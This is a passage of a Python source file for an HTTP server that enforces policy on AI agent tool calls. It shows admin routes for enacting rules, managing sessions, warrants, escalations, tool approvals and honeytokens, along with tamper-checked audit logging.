                                    f"confirm to keep `{r_tool}` or re-enter using the registered tool name."
                                )
                        if extra_clars:
                            res = res.model_copy(update={"clarifications": list(res.clarifications) + extra_clars})
                except TamperError:
                    pass
            draft_id = secrets.token_hex(8)
            with self.lock:
                while len(self.drafts) >= MAX_DRAFTS:
                    self.drafts.pop(next(iter(self.drafts)))
                self.drafts[draft_id] = res
            resp: dict[str, Any] = {"draft_id": draft_id, "result": res.model_dump(mode="json")}
            if resolutions:
                resp["tool_resolutions"] = resolutions
            return 200, resp
        if parts == ["laws", "confirm"]:
            raw_secret = body.get("secret_value")
            if raw_secret is not None:
                if not isinstance(raw_secret, str):
                    raise HttpError(400, {"error": "invalid_secret_value", "detail": "secret_value must be a string"})
                try:
                    _build_token("HT-SECRET-CHECK", "bound_secret", raw_secret)
                except ValueError as e:
                    raise HttpError(400, {"error": "invalid_secret_value", "detail": str(e)}) from None
            with self.lock:
                res = self.drafts.get(str(body.get("draft_id")))
                if res is None:
                    raise HttpError(404, {"error": "unknown_draft"})
                if res.rejected:
                    raise HttpError(400, {"error": "rejected", "rejected": res.rejected.model_dump(mode="json")})
                if (res.low_confidence or res.clarifications) and body.get("override_low_confidence") is not True:
                    raise HttpError(409, {"error": "clarifications_required", "clarifications": res.clarifications})
                overrode_low_conf = bool(
                    (res.low_confidence or res.clarifications) and body.get("override_low_confidence") is True
                )
                skipped_clars = len(res.clarifications) if overrode_low_conf else 0
                del self.drafts[str(body["draft_id"])]
            bound_meta: dict[str, str] | None = None
            with (self.eval_lock if raw_secret is not None else contextlib.nullcontext()), self.law_lock:
                try:
                    self._anchored_laws()  # never let a new law paper over a deleted or rolled-back file
                    if raw_secret is not None:
                        self.verify_state_anchors()
                        self.honeytokens.current_hmac()
                except TamperError as e:
                    raise HttpError(403, {"ok": False, "error": _tamper_error_code(e)}) from None
                added = self.laws.append(res.rules)
                total, ts = len(self.laws.load()), self.now().isoformat()
                anchor_reason = "enacted " + ",".join(r.id for r in added)
                if overrode_low_conf:
                    anchor_reason += f" override_low_confidence=true skipped_clarifications={skipped_clars}"
                self.audit.append_law_anchor(total, self.laws.current_hmac(), anchor_reason, ts)
                if raw_secret is not None:
                    bound_meta = self.honeytokens.register(f"HT-SECRET-{added[0].id}", "bound_secret", raw_secret)
                    self.audit.append_admin_event("honeytoken_planted", "__admin__",
                                                  f"bound secret for {added[0].id} token={bound_meta['token_id']}", ts,
                                                  honeytokens_hmac=self.honeytokens.current_hmac() or None)
            resp = {"ok": True, "added": [r.model_dump(mode="json") for r in added], "total": total}
            return 200, ({**resp, "bound_secret": bound_meta} if bound_meta is not None else resp)
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] in ("revoke", "reset"):
            sid, is_reset = parts[1], parts[2] == "reset"
            with self.eval_lock:
                try:
                    self.verify_state_anchors()
                    with self.lock:
                        self.sessions.pop(sid, None)
                        self.session_tokens = {t: s for t, s in self.session_tokens.items() if s != sid}
                        if is_reset:
                            self.compromised_sessions.discard(sid)
                    self.window.clear(sid)
                    self.budgets.clear(sid, session_only=not is_reset)
                    bud_hmac = self.budgets.current_hmac() or None
                except TamperError as e:
                    raise HttpError(403, {"ok": False, "error": _tamper_error_code(e)}) from None
                self.audit.append_admin_event(
                    "admin_session_reset" if is_reset else "admin_session_revoke",
                    sid, "admin reset session" if is_reset else "admin revoked session",
                    self.now().isoformat(), budgets_hmac=bud_hmac,
                )
            self.cancel_escalations("session_reset" if is_reset else "session_revoked", sid)
            return 200, {"ok": True, "session_id": sid, ("reset" if is_reset else "revoked"): True}
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "token":
            sid = parts[1].strip()
            if not sid or len(sid) > 128:
                raise HttpError(400, {"error": "invalid_session_id"})
            tok = secrets.token_urlsafe(32)
            with self.eval_lock:
                with self.lock:
                    self.session_tokens = {t: s for t, s in self.session_tokens.items() if s != sid}
                    self.session_tokens[tok.encode()] = sid
                    self.compromised_sessions.discard(sid)
                    self.sessions.setdefault(sid, SessionState(session_id=sid))
                self.audit.append_admin_event("admin_session_token", sid, "admin issued session token",
                                              self.now().isoformat())
            return 200, {"session_id": sid, "token": tok}
        if len(parts) == 2 and parts[0] == "sessions":
            if not set(body) <= SESSION_FIELDS:
                raise HttpError(400, {"error": "unknown_fields", "fields": sorted(set(body) - SESSION_FIELDS)})
            with self.lock:
                old = self.sessions.get(parts[1], SessionState(session_id=parts[1])).model_dump()
                update = {k: v for k, v in body.items() if k != "step_up_auth"}
                if body.get("step_up_auth") is True:
                    update["last_step_up_ts"] = self.now().timestamp()
                elif body.get("step_up_auth") is False:
                    update["last_step_up_ts"] = None
                self.sessions[parts[1]] = s = SessionState.model_validate({**old, **update})
            changed = ",".join(sorted(body)) or "none"
            self.audit.append_admin_event("admin_session_update", parts[1],
                                          f"admin updated session fields={changed}", self.now().isoformat())
            return 200, s.model_dump(mode="json")
        if len(parts) == 3 and parts[0] == "escalations" and parts[2] in ("approve", "deny", "decide"):
            choice = {"approve": "approve", "deny": "deny"}.get(parts[2]) or body.get("decision")
            if choice not in ("approve", "deny"):
                raise HttpError(400, {"error": "decision must be 'approve' or 'deny'"})
            return self.decide_escalation(parts[1], choice == "approve", body.get("expected_call_hash"))
        if parts == ["warrants"]:
            call = ToolCall.model_validate({
                "tool": body.get("tool", ""),
                "args": body.get("args") or {},
                "channel": body.get("channel", "tool"),
                "target_agent": body.get("target_agent"),
                "session_id": body.get("session_id", "default"),
            })
            ttl_raw = body.get("ttl_s", MAX_WARRANT_TTL_S)
            law_ids = [str(x) for x in (body.get("law_ids") or [])]
            esc_id = str(body.get("escalation_id") or f"warrant-{secrets.token_hex(6)}")
            ch = call_hash(call)
            ts = self.now()
            try:
                warrant = self.warrants.issue(call, ch, law_ids, esc_id,
                                              ts.timestamp(), ttl_s=float(ttl_raw))
            except (ValueError, TypeError) as e:
                raise HttpError(400, {"error": "invalid_warrant_request", "detail": str(e)}) from None
            self.audit.append_admin_event(
                "warrant_issued", call.session_id,
                f"admin issued warrant ttl_s={float(ttl_raw):g}", ts.isoformat(),
                tool=self.sanitize_tool_label(call.tool), warrant_id=warrant.warrant_id, call_hash=ch,
            )
            return 200, {"ok": True, "warrant": warrant.model_dump(mode="json")}
        if parts == ["tools", "sync"]:
            tools_list = body.get("tools")
            if not isinstance(tools_list, list):
                raise HttpError(400, {"error": "tools must be a list"})
            try:
                out = self.sync_tools(tools_list)
            except TamperError:
                raise HttpError(403, {"ok": False, "error": "registry_tampered"}) from None
            except ValueError as e:
                raise HttpError(400, {"error": "invalid_tool", "detail": str(e)}) from None
            return 200, {"ok": True, **out}
        if parts == ["tools", "resolve"]:
            span = str(body.get("span") or "")
            try:
                self.load_registry()
                return 200, resolve_tool(span, self.registry)
            except TamperError:
                raise HttpError(403, {"ok": False, "error": "registry_tampered"}) from None
        if len(parts) == 3 and parts[0] == "tools" and parts[2] == "approve":
            name = parts[1]
            cats = body.get("categories")
            if not isinstance(cats, list):
                raise HttpError(400, {"error": "categories must be a list"})
            raw_dc = body.get("data_classes")
            if raw_dc is not None and (not isinstance(raw_dc, list) or any(not isinstance(x, str) for x in raw_dc)):
                raise HttpError(400, {"error": "data_classes must be a list of strings"})
            ack_dropped = body.get("acknowledge_dropped_categories") is True
            ts = self.now().isoformat()
            try:
                enacted_rules = self.load_laws()
            except TamperError:
                raise HttpError(403, {"ok": False, "error": "laws_tampered"}) from None
            enacted_categories = {c for r in enacted_rules for c in getattr(r, "categories", ())}
            protected_categories = enacted_categories | HIGH_RISK_CATEGORIES
            with self.registry_lock:
                try:
                    self._anchored_registry()
                    rec = self.registry.approve(
                        name,
                        [str(c) for c in cats],
                        ts,
                        data_classes=raw_dc,
                        protected_categories=protected_categories,
                        acknowledge_dropped_categories=ack_dropped,
                    )
                except KeyError:
                    raise HttpError(404, {"error": "unknown_tool"}) from None
                except DroppedSuggestedCategoriesError as e:
                    raise HttpError(409, {
                        "ok": False,
                        "error": "dropped_suggested_categories",
                        "tool": e.tool,
                        "suggested_categories": e.suggested_categories,
                        "dropped_categories": e.dropped_categories,
                        "hint": "Pass acknowledge_dropped_categories=true to confirm omitting suggested risk categories.",
                    }) from None
                except ValueError as e:
                    raise HttpError(400, {"error": "invalid_categories", "detail": str(e)}) from None
                except TamperError:
                    raise HttpError(403, {"ok": False, "error": "registry_tampered"}) from None
                reg_count = len(self.registry.load())
                reg_hmac = self.registry.current_hmac()
                dropped_all = [c for c in rec.suggested_categories if c not in rec.categories]
                reason = f"approved with categories={list(rec.categories)}"
                if dropped_all:
                    reason += f" dropped_categories={dropped_all}"
                    if ack_dropped:
                        reason += " acknowledge_dropped_categories=true"
                self.audit.append_tool_event(
                    "tool_approved", self.sanitize_tool_label(rec.name),
                    reason, ts,
                    registry_count=reg_count, registry_hmac=reg_hmac,
                )
            return 200, {"ok": True, "tool": rec.model_dump(mode="json")}
        if parts == ["honeytokens"]:
            with self.eval_lock:
                try:
                    self.verify_state_anchors()
                    if "tokens" in body:
                        raw_tokens = body.get("tokens")
                        if not isinstance(raw_tokens, list) or not raw_tokens:
                            raise ValueError("tokens must be a non-empty list")
                        added = self.honeytokens.register_many(raw_tokens)
                    else:
                        added = [self.honeytokens.register(
                            str(body.get("token_id", "")),
                            str(body.get("category", "")),
                            str(body.get("value", "")),
                        )]
                except TamperError:
                    raise HttpError(403, {"ok": False, "error": "honeytokens_tampered"}) from None
                except ValueError as e:
                    raise HttpError(400, {"error": "invalid_honeytoken", "detail": str(e)}) from None
                planted_ids = ",".join(a["token_id"] for a in added)
                ht_hmac = self.honeytokens.current_hmac() or None
                self.audit.append_admin_event("honeytoken_planted", "__admin__",
                                              f"planted honeytokens={planted_ids}", self.now().isoformat(),
                                              honeytokens_hmac=ht_hmac)
                total = len(self.honeytokens.list_metadata())
            return 200, {"ok": True, "added": added, "total": total}
        raise HttpError(404, {"error": "not_found"})

    def admin_get(self, parts: list[str]) -> tuple[int, dict]:
        signed_routes = {
            ("laws",): ("rules", [], lambda: [r.model_dump(mode="json") for r in self.load_laws()]),
            ("laws", "openshell"): ("yaml", "", lambda: to_openshell_yaml(self.load_laws())),
            ("laws", "export-tests"): ("pytest_code", "", lambda: generate_pytest(self.load_laws())),
            ("tools",): ("tools", {}, lambda: {k: v.model_dump(mode="json") for k, v in sorted(self.load_registry().items())}),
        }
        if (spec := signed_routes.get(tuple(parts))) is not None:
            key, empty, fn = spec
            try:
                return 200, {"valid": True, key: fn()}
            except TamperError:
                return 200, {"valid": False, key: empty}
        if parts == ["audit"]:
            try:
                entries = [e.model_dump(mode="json") for e in self.audit.entries()]
            except TamperError:
                entries = []
            return 200, {"valid": self.audit.verify_chain(), "entries": entries}
        if parts == ["escalations"]:
            return 200, {"pending": self.pending_escalations()}
        if parts == ["honeytokens"]:
            with self.lock:
                comp = sorted(self.compromised_sessions)
            try:
                return 200, {"valid": True, "tokens": self.honeytokens.list_metadata(), "compromised_sessions": comp}
            except TamperError:
                return 200, {"valid": False, "tokens": [], "compromised_sessions": comp}
        raise HttpError(404, {"error": "not_found"})

    def healthz(self) -> dict:
        try:
            count, valid = len(self.load_laws()), True
        except TamperError:
            count, valid = 0, False
        audit_valid = self.audit.verify_chain()
        return {"ok": bool(valid and audit_valid), "laws_count": count, "laws_valid": valid, "audit_valid": audit_valid}


def _tag(law_ids: list[str]) -> str:
    return f"[{', '.join(law_ids)}]"


class Handler(BaseHTTPRequestHandler):
    server: ThreadingHTTPServer

    def log_message(self, *args: object) -> None:
        return

    def _send(self, code: int, obj: dict) -> None:
        raw = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def _body(self) -> dict:
        try:
            n = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            raise HttpError(400, {"error": "bad_length"}) from None
        if not 0 <= n <= MAX_BODY:
            raise HttpError(413, {"error": "too_large"})
        try:
            body = json.loads(self.rfile.read(n) or b"{}")
        except (json.JSONDecodeError, UnicodeDecodeError):
            raise HttpError(400, {"error": "bad_json"}) from None
        if not isinstance(body, dict):
            raise HttpError(400, {"error": "bad_json"})
        return body

    def _route(self, method: str) -> tuple[int, dict]:
        app: Enforcer = self.server.app
        path = urlsplit(self.path).path
        if method == "GET" and path == "/healthz":
            return 200, app.healthz()
        role, bound_session = app.auth(self.headers.get("Authorization", ""))
        if path == "/tools/call" and method == "POST":
            if role != "agent" or bound_session is None:
                raise HttpError(401, {"error": "unauthorized"})
            return app.tools_call(self._body(), bound_session=bound_session)
        if path == "/mcp" and method == "POST":  # MCP JSON-RPC: same token rules and checks as /tools/call
            if role != "agent" or bound_session is None:
                raise HttpError(401, {"error": "unauthorized"})
            reply = handle_jsonrpc(self._body(), app, bound_session=bound_session)
            return (202, {}) if reply is None else (200, reply)
        if path.startswith("/admin/"):
            if role is None:
                raise HttpError(401, {"error": "unauthorized"})
            if role != "admin":
                raise HttpError(403, {"error": "forbidden"})
            parts = path.removeprefix("/admin/").strip("/").split("/")
            return app.admin_post(parts, self._body()) if method == "POST" else app.admin_get(parts)
        raise HttpError(404, {"error": "not_found"})

    def _handle(self, method: str) -> None:
        try:
            self._send(*self._route(method))
        except HttpError as e:
            self._send(e.code, e.body)
        except ValidationError as e:
            self._send(400, {"error": "invalid", "detail": e.errors(include_input=False, include_url=False)})
        except Exception:
            self._send(500, {"error": "internal"})

    def do_GET(self) -> None:  # noqa: N802
        self._handle("GET")

    def do_POST(self) -> None:  # noqa: N802
        self._handle("POST")


class _Server(ThreadingHTTPServer):
    request_queue_size = 64
    daemon_threads = True

    def server_close(self) -> None:
        try:
            if hasattr(self, "app"):
                self.app.close()
        finally:
            super().server_close()


def create_server(state_dir, admin_token, agent_token, hmac_key, host="127.0.0.1", port=0,
                  upstream_url="", upstream_token="", clock=None, detector=None,
                  escalation_timeout_s: float | None = None,
                  honeytokens: HoneytokenRegistry | None = None,
                  upstream_mcp_cmd: str = "", upstream_mcp_url: str = "") -> ThreadingHTTPServer:
    """Build (not start) a server. clock() may return epoch seconds or an aware datetime.
    escalation_timeout_s: how long a held call waits for the admin (default $ESCALATION_TIMEOUT_S or 120)."""
    key = hmac_key.encode() if isinstance(hmac_key, str) else hmac_key
    app = Enforcer(state_dir, admin_token, agent_token, key, upstream_url, upstream_token, clock, detector,
                   escalation_timeout_s, honeytokens=honeytokens,
                   upstream_mcp_cmd=upstream_mcp_cmd, upstream_mcp_url=upstream_mcp_url)
    srv = _Server((host, port), Handler)
    srv.app = app
    return srv


def main() -> None:
    env = os.environ
    host = env.get("ENFORCER_HOST", "127.0.0.1")
    _check_non_loopback_dev_tokens(host, env)
    srv = create_server(
        env.get("ENFORCER_STATE_DIR", "enforcer_state"), env.get("ADMIN_TOKEN", ""), env.get("AGENT_TOKEN", ""),
        env.get("ENFORCER_HMAC_KEY", ""), host=host, port=int(env.get("ENFORCER_PORT", "8095")),
        upstream_url=env.get("UPSTREAM_URL", ""), upstream_token=env.get("UPSTREAM_TOKEN", ""),
        upstream_mcp_cmd=env.get("UPSTREAM_MCP_CMD", ""), upstream_mcp_url=env.get("UPSTREAM_MCP_URL", ""))
    print(f"enforcer on http://{host}:{srv.server_address[1]}", flush=True)
    try:
        srv.serve_forever()
    finally:
        srv.server_close()


if __name__ == "__main__":
    main()
